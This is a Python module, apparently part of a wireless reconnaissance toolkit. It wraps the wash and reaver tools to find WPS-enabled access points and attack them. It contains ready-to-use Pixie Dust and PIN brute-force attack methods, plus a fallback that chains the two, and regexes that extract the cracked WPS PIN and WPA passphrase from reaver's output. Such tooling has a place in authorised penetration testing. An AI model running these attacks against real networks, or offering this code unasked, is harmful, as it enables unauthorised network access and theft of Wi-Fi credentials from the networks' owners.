"""WPS scanning and Reaver wrappers."""

from __future__ import annotations

import json
import re
import shutil
import subprocess
import time
from pathlib import Path
from typing import Callable, Optional


def _iface_exists(iface: str) -> bool:
    """Check that a network interface exists in the OS."""
    try:
        r = subprocess.run(["ip", "link", "show", iface],
                          capture_output=True, text=True, timeout=5)
        return r.returncode == 0
    except Exception:
        return False


PIN_RE = re.compile(r"(?:WPS PIN|Pin|PIN)\s*[:=]\s*'?([0-9]{4,8})'?", re.I)
PSK_RE = re.compile(r"(?:WPA PSK|PSK|passphrase)\s*[:=]\s*'?([^'\r\n]+)'?", re.I)


def parse_reaver_output(output: str) -> dict:
    pin = PIN_RE.search(output)
    psk = PSK_RE.search(output)
    return {
        "pin": pin.group(1) if pin else None,
        "psk": psk.group(1).strip() if psk else None,
        "success": bool(pin or psk),
    }


def detect_wps_from_beacon(pkt) -> dict:
    try:
        from scapy.all import Dot11Elt
        elt = pkt.getlayer(Dot11Elt)
        while elt:
            info = bytes(elt.info or b"")
            if elt.ID == 221 and (b"\x00\x50\xf2\x04" in info or b"WPS" in info):
                version = "1.0" if b"\x10\x4a\x00\x01\x10" in info else "2.0" if b"\x10\x4a\x00\x01\x20" in info else "unknown"
                return {"wps": True, "version": version, "pixie_likely": version in ("1.0", "unknown")}
            elt = elt.payload.getlayer(Dot11Elt)
    except Exception:
        pass
    return {"wps": False, "version": None, "pixie_likely": False}


class WPSAttacker:
    def __init__(self, interface: str = "wlan0mon", session_dir: str = "output/sessions/wps"):
        self.interface = interface
        self.session_dir = Path(session_dir)
        self.session_dir.mkdir(parents=True, exist_ok=True)

    def scan(self, timeout: int = 30) -> list[dict]:
        if not shutil.which("wash"):
            raise RuntimeError("wash not found. Install: sudo pacman -S reaver  or  apt install reaver")
        if not _iface_exists(self.interface):
            raise RuntimeError(
                f"Interface '{self.interface}' not found. "
                "Enable monitor mode first: netrecon wifi monitor --interface wlan0"
            )
        proc = subprocess.run(
            ["wash", "-i", self.interface],
            capture_output=True,
            text=True,
            timeout=timeout,
        )
        targets = parse_wash_output(proc.stdout)
        (self.session_dir / "wps_targets.json").write_text(json.dumps(targets, indent=2))
        return targets

    def _run_reaver(self, args: list[str], on_output: Optional[Callable[[str], None]] = None) -> dict:
        if not shutil.which("reaver"):
            raise RuntimeError("reaver not found. Install: sudo pacman -S reaver  or  apt install reaver")
        # Extract interface from args (it follows -i)
        iface = self.interface
        for i, arg in enumerate(args):
            if arg == "-i" and i + 1 < len(args):
                iface = args[i + 1]
                break
        if not _iface_exists(iface):
            raise RuntimeError(
                f"Interface '{iface}' not found. "
                "Enable monitor mode first: netrecon wifi monitor --interface wlan0"
            )

        proc = subprocess.Popen(args, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
        output = []
        for line in proc.stdout or []:
            line = line.rstrip()
            output.append(line)
            if on_output:
                on_output(line)
        proc.wait()
        parsed = parse_reaver_output("\n".join(output))
        parsed["output"] = "\n".join(output)
        return parsed

    def pixie_dust(self, bssid: str, interface: Optional[str] = None, on_output: Optional[Callable[[str], None]] = None) -> dict:
        iface = interface or self.interface
        return self._run_reaver(["reaver", "-i", iface, "-b", bssid, "-K", "1", "-vv"], on_output)

    def pin_bruteforce(
        self,
        bssid: str,
        interface: Optional[str] = None,
        delay: float = 1.0,
        on_output: Optional[Callable[[str], None]] = None,
    ) -> dict:
        iface = interface or self.interface
        return self._run_reaver(["reaver", "-i", iface, "-b", bssid, "-d", str(delay), "-vv"], on_output)

    def pin_smart(self, bssid: str, interface: Optional[str] = None, delay: float = 1.0, on_output: Optional[Callable[[str], None]] = None) -> dict:
        pixie = self.pixie_dust(bssid, interface, on_output)
        if pixie.get("success"):
            return pixie
        time.sleep(max(0.0, delay))
        return self.pin_bruteforce(bssid, interface, delay, on_output)


def parse_wash_output(output: str) -> list[dict]:
    targets = []
    for line in output.splitlines():
        line = line.strip()
        if not re.match(r"^[0-9A-Fa-f:]{17}\s+", line):
            continue
        parts = line.split()
        if len(parts) < 6:
            continue
        version = parts[3]
        targets.append({
            "bssid": parts[0].upper(),
            "channel": parts[1],
            "rssi": parts[2],
            "wps_version": version,
            "locked": parts[4],
            "essid": " ".join(parts[5:]),
            "pixie_likely": version.startswith("1."),
        })
    return targets
